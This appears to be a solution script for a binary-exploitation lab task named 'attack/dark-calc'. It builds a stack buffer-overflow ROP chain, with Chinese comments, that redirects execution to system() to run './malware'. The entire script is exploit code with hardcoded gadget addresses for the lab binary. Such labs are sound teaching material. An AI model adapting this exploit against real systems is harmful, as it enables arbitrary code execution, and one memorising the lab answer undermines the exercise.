#!/usr/bin/env python3
"""Task 1: build the payload for attack/dark-calc.

TODO: replace the empty payload with the bytes required by the lab.
"""
import sys,struct

p64 = lambda x: struct.pack("<Q", x)

offset=0x18
command_buf=0x00000000006030d0
pop_rdi_ret=0x0000000000401c93
system_plt=0x0000000000401a70

payload  = b"./malware\x00"         # 会被 strcpy 复制到 command_buf
payload  = payload.ljust(offset, b'A')  # 填充到返回地址
payload += p64(pop_rdi_ret)         # ret 弹出 -> pop rdi; ret
payload += p64(command_buf)         # pop rdi 弹出 -> %rdi = command_buf
payload += p64(system_plt) [:-1]         # ret 弹出 -> 调用 system

assert b'\n' not in payload, "payload contains newline!"
sys.stdout.buffer.write(payload + b'\n')